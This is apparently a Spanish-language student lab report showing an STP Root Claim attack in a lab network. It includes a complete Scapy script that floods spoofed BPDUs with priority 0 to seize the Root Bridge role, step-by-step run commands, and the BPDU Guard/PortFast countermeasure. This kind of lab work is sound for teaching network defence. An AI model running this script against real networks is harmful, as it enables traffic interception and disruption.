# Ataque STP Claim Root Attack
**Nombre:** Henry Vicente Quezada | **Matrícula:** 2025-1332 | **Fecha:** Junio 2026

---

## 🎬 Video Demostrativo
https://youtu.be/lF_L_y3CoJY?list=PLhmycmsx2nBtM_kPjpLdj-vl3sWWjShMS

---

## 1. Objetivo del Laboratorio
Demostrar cómo un atacante puede manipular el protocolo STP (Spanning Tree Protocol) enviando BPDUs con prioridad 0 para convertirse en el Root Bridge de la red, redirigiendo el tráfico por la máquina atacante, y aplicar BPDU Guard como contramedida.

---

## 2. Objetivo del Script
Enviar BPDUs de configuración STP con prioridad 0 (la más alta posible) para que el switch víctima elija al atacante como Root Bridge, permitiendo interceptar y manipular el tráfico de la red.

### 2.1 Parámetros Usados
| Parámetro | Descripción | Valor por defecto |
|---|---|---|
| `interfaz` | Interfaz de red del atacante | Requerido (ej: `eth0`) |
| `intervalo` | Segundos entre BPDUs enviados | 2 |

### 2.2 Requisitos
- Sistema operativo: **Kali Linux**
- Python 3.x
- Librería Scapy: `pip install scapy`
- Permisos de root: `sudo`
- Conectividad con el switch objetivo

---

## 3. Funcionamiento del Script
1. Obtiene la MAC de la interfaz atacante
2. Construye un BPDU de configuración STP con prioridad Root ID = 0
3. Establece la MAC del atacante como Root Bridge MAC
4. Envía el BPDU al multicast STP `01:80:c2:00:00:00`
5. Repite cada 2 segundos (Hello Time estándar de STP)
6. El switch recibe el BPDU con prioridad 0 y elige a Kali como Root Bridge

```bash
Crear y guardar el script:
bash
nano /home/kali-linux/stp_root_attack.py

Pega el contenido del script, luego guarda con Ctrl+O → Enter → Ctrl+X

Dar permisos de ejecución:
bash
chmod +x /home/kali-linux/stp_root_attack.py

🪜 Pasos de ejecución
Paso 1 — SW1: Ver Root Bridge antes del ataque
bash
show spanning-tree vlan 10

Debe mostrar SW1 como Root Bridge

Paso 2 — Kali: Ejecutar el ataque
bash
sudo python3 /home/kali-linux/stp_root_attack.py eth0

Paso 3 — SW1: Verificar que Kali es el nuevo Root Bridge
bash
show spanning-tree vlan 10

Debe mostrar la MAC de Kali como Root Bridge ✅

Paso 4 — Kali: Detener el ataque
Ctrl+C

Paso 5 — SW1: Aplicar contramedida
bash
conf t
interface e0/1
 spanning-tree portfast
 spanning-tree bpduguard enable
exit
interface e0/2
 spanning-tree portfast
 spanning-tree bpduguard enable
exit
interface e0/3
 spanning-tree portfast
 spanning-tree bpduguard enable
exit
end
write memory

Paso 6 — Kali: Ejecutar ataque de nuevo
bash
sudo python3 /home/kali-linux/stp_root_attack.py eth0

Paso 7 — SW1: Verificar bloqueo
bash
show spanning-tree vlan 10
show interfaces e0/3 status

El puerto e0/3 debe estar en estado err-disabled ✅


🐍 Script — stp_root_attack.py
python#!/usr/bin/env python3
# =============================================================
# Nombre:     Henry Vicente Quezada
# Matricula:  2025-1332
# Ataque:     STP Root Claim - BPDU Spoofing
# Fecha:      2026
# =============================================================
from scapy.all import *
import sys
import time

def stp_root_attack(iface, interval=2):
    attacker_mac = get_if_hwaddr(iface)
    print("=" * 55)
    print("       ATAQUE STP ROOT CLAIM")
    print("       Autor: Henry Vicente Quezada")
    print("       Matricula: 2025-1332")
    print("=" * 55)
    print(f"[*] Interfaz     : {iface}")
    print(f"[*] MAC atacante : {attacker_mac}")
    print(f"[*] Prioridad    : 0 (maxima posible)")
    print(f"[*] Presiona Ctrl+C para detener\n")

    bpdu = (
        Ether(src=attacker_mac, dst="01:80:c2:00:00:00") /
        LLC(dsap=0x42, ssap=0x42, ctrl=0x03) /
        STP(
            proto=0,
            version=0,
            bpdutype=0,
            bpduflags=0,
            rootid=0,
            rootmac=attacker_mac,
            pathcost=0,
            bridgeid=0,
            bridgemac=attacker_mac,
            portid=0x8001,
            age=0,
            maxage=20,
            hellotime=2,
            fwddelay=15
        )
    )

    count = 0
    try:
        while True:
            sendp(bpdu, iface=iface, verbose=False)
            count += 1
            print(f"\r[+] BPDUs enviados: {count} | Root MAC: {attacker_mac}", end="")
            time.sleep(interval)
    except KeyboardInterrupt:
        print(f"\n\n[+] Ataque detenido. BPDUs enviados: {count}")

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("\nUso: sudo python3 stp_root_attack.py <interfaz>")
        print("Ejemplo: sudo python3 stp_root_attack.py eth0\n")
        sys.exit(1)
    iface = sys.argv[1]
    interval = float(sys.argv[2]) if len(sys.argv) > 2 else 2
    stp_root_attack(iface, interval)

🛡️ Contramedida aplicada
PortFast + BPDU Guard en SW1:

SW1(config)# interface e0/1
SW1(config-if)# spanning-tree portfast
SW1(config-if)# spanning-tree bpduguard enable
SW1(config)# interface e0/2
SW1(config-if)# spanning-tree portfast
SW1(config-if)# spanning-tree bpduguard enable
SW1(config)# interface e0/3
SW1(config-if)# spanning-tree portfast
SW1(config-if)# spanning-tree bpduguard enable
SW1(config)# end
SW1# write memory

! Verificación
SW1# show spanning-tree vlan 10
SW1# show interfaces e0/3 status
SW1# show spanning-tree inconsistentports
```

---

## 4. Documentación de la Red

### Topología
<img width="710" height="595" alt="image" src="https://github.com/user-attachments/assets/9670d487-5bd1-4c61-9722-add9f954ae9c" />

### Tabla de Direccionamiento
| Dispositivo | Interfaz | VLAN | IP | Máscara | Rol |
|---|---|---|---|---|---|
| R1 | e0/0.10 | 10 | 10.13.32.1 | /24 | Gateway VLAN10 |
| R1 | e0/0.20 | 20 | 10.13.33.1 | /24 | Gateway VLAN20 |
| R1 | e0/0.99 | 99 | 10.13.99.1 | /24 | Gateway Management |
| SW1 | vlan 99 | 99 | 10.13.99.2 | /24 | **Root Bridge legítimo** |
| VPC10 | eth0 | 10 | 10.13.32.11 | /24 | Cliente VLAN10 |
| VPC20 | eth0 | 20 | 10.13.33.11 | /24 | Cliente VLAN20 |
| Kali | eth0 | 10 | 10.13.32.5 | /24 | **Atacante / Root Bridge falso** |

### Estado STP antes del ataque
| Campo | Valor |
|---|---|
| Root Bridge | SW1 |
| Prioridad SW1 | 32778 |
| MAC SW1 | aabb.cc00.0200 |

### Interfaces SW1
| Puerto | Modo | VLAN | Conectado a |
|---|---|---|---|
| e0/0 | Trunk 802.1q | 10,20,99 | R1 |
| e0/1 | Access | 10 | VPC10 |
| e0/2 | Access | 20 | VPC20 |
| e0/3 | Access | 10 | **Kali Linux** |

---

## 5. Capturas de Pantalla

### Antes del ataque
<img width="689" height="492" alt="image" src="https://github.com/user-attachments/assets/ce742ab3-8fd5-42bb-a053-acc35b8b8ad6" />

> 📷 `SW1# show spanning-tree vlan 10` — SW1 como Root Bridge (prioridad 32778)

### Script en ejecución
<img width="714" height="557" alt="image" src="https://github.com/user-attachments/assets/d94c834a-e925-4adb-91e3-cb4ec7c6f4a9" />

> 📷 Kali ejecutando `stp_root_attack.py` enviando BPDUs

### Durante el ataque
<img width="752" height="541" alt="image" src="https://github.com/user-attachments/assets/f3420e04-a9d1-4bf5-9ffc-c3cda30f2b2b" />

> 📷 `SW1# show spanning-tree vlan 10` — MAC de Kali como Root Bridge prioridad 0

### Contramedida aplicada
<img width="710" height="506" alt="image" src="https://github.com/user-attachments/assets/acaa3346-c28e-4d24-b24f-f023f69c14cf" />

> 📷 `SW1# show interfaces e0/3 status` — puerto en `err-disabled` tras BPDU Guard>

```

BPDU Guard deshabilita automáticamente cualquier puerto de acceso que reciba un BPDU. Cuando Kali envía BPDUs, el puerto e0/3 entra en estado `err-disabled` inmediatamente, bloqueando el ataque. PortFast se habilita junto a BPDU Guard en puertos de acceso de usuario final.
